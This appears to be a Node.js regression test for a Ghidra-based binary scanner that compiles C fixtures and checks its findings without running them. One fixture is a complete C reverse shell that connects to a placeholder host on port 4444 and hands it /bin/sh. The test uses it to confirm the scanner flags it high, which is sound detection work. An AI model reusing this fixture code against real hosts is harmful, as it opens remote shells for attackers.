// scan-rules/2 binary-lane regression with REAL Ghidra: compile inert C fixtures, inspect them, NEVER run them.
// (a) a network-only client no longer warns on its socket imports; (b) a reverse shell (socket+connect+dup2+execve)
// is still flagged high via network-exec-capability; (c) the load-only PARTIAL pass is labelled and never passes.
// Heavy (Ghidra): run under the shared heavy lock with SCRIPTURE_GHIDRA_HOME and JAVA_HOME set.
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import crypto from 'node:crypto';
import { execFileSync } from 'node:child_process';
import { scanFile, scanBinaryPartial } from '../scan.mjs';

const ghidra = process.env.SCRIPTURE_GHIDRA_HOME; const jdk = process.env.JAVA_HOME;
let cc = null; try { execFileSync('cc', ['--version'], { stdio: 'ignore' }); cc = 'cc'; } catch {}
const skip = !(process.platform === 'darwin' && ghidra && jdk && cc) && 'Requires macOS, cc, SCRIPTURE_GHIDRA_HOME and JAVA_HOME (heavy: hold the shared lock)';

const SRC = {
  netclient: '#include <arpa/inet.h>\n#include <sys/socket.h>\n#include <stdio.h>\n#include <unistd.h>\nint main(void){int s=socket(AF_INET,SOCK_STREAM,0);struct sockaddr_in a={0};a.sin_family=AF_INET;a.sin_port=htons(80);a.sin_addr.s_addr=inet_addr("127.0.0.1");if(connect(s,(struct sockaddr*)&a,sizeof a))return 1;write(s,"HEAD / HTTP/1.0\\r\\n\\r\\n",19);char b[256];ssize_t n=read(s,b,sizeof b-1);if(n>0){b[n]=0;fputs(b,stdout);}close(s);return 0;}\n',
  revshell: '#include <arpa/inet.h>\n#include <sys/socket.h>\n#include <unistd.h>\nint main(void){int s=socket(AF_INET,SOCK_STREAM,0);struct sockaddr_in a={0};a.sin_family=AF_INET;a.sin_port=htons(4444);a.sin_addr.s_addr=inet_addr("203.0.113.9");if(connect(s,(struct sockaddr*)&a,sizeof a))return 1;dup2(s,0);dup2(s,1);dup2(s,2);char*v[]={"/bin/sh","-i",0};execve("/bin/sh",v,0);return 0;}\n',
};
let dir; const bin = {};
test.before(() => {
  if (skip) return;
  dir = fs.mkdtempSync(path.join(os.tmpdir(), 'armor-netcal-'));
  for (const [k, src] of Object.entries(SRC)) { fs.writeFileSync(path.join(dir, `${k}.c`), src); execFileSync(cc, ['-O1', '-o', path.join(dir, k), path.join(dir, `${k}.c`)]); bin[k] = path.join(dir, k); }
});
test.after(() => { if (dir) fs.rmSync(dir, { recursive: true, force: true }); });
const policy = () => ({ scan: { ghidra_home: ghidra, jdk_home: jdk, timeout_s: 600 } });
const store = () => fs.mkdtempSync(path.join(dir, 'store-'));

test('real Ghidra: network-only client — socket imports recorded at info, no import-driven high', { skip, timeout: 600000 }, async () => {
  const { record } = await scanFile(bin.netclient, { policy: policy(), storeDir: store() });
  const imp = record.findings.filter((f) => f.rule === 'dangerous-import');
  assert.ok(imp.some((f) => f.location === 'import: connect'), 'connect is still recorded');
  assert.ok(imp.every((f) => f.severity === 'info'), JSON.stringify(imp.map((f) => [f.location, f.severity])));
  assert.ok(!record.findings.some((f) => f.rule === 'network-exec-capability'));
  assert.ok(!record.findings.some((f) => f.rule === 'dangerous-import' && f.severity === 'high'));
});

test('real Ghidra: C reverse shell — network-exec-capability high names connect, dup2 and execve', { skip, timeout: 600000 }, async () => {
  const { record } = await scanFile(bin.revshell, { policy: policy(), storeDir: store() });
  const c = record.findings.find((f) => f.rule === 'network-exec-capability');
  assert.equal(c?.severity, 'high');
  for (const name of ['connect', 'dup2', 'execve']) assert.match(c.detail, new RegExp(`\\b${name}\\b`));
  assert.ok(['warn', 'critical'].includes(record.verdict), record.verdict);
});

test('real Ghidra: the load-only PARTIAL pass is labelled partial and never passes', { skip, timeout: 600000 }, async () => {
  const sha = crypto.createHash('sha256').update(fs.readFileSync(bin.revshell)).digest('hex');
  const rec = await scanBinaryPartial(bin.revshell, { policy: policy(), storeDir: store(), targetSha: sha, engineError: 'test: simulated engine failure' });
  assert.equal(rec.analysis_confidence, 'partial');
  assert.ok(['partial', 'critical'].includes(rec.verdict));
  assert.match(rec.engine.version, /load-only -noanalysis/);
  assert.ok(rec.findings.some((f) => f.rule === 'partial-analysis'));
  assert.ok(rec.shortfalls.some((s) => s.kind === 'partial-analysis'));
  assert.ok(rec.risk.tier >= 1);
});
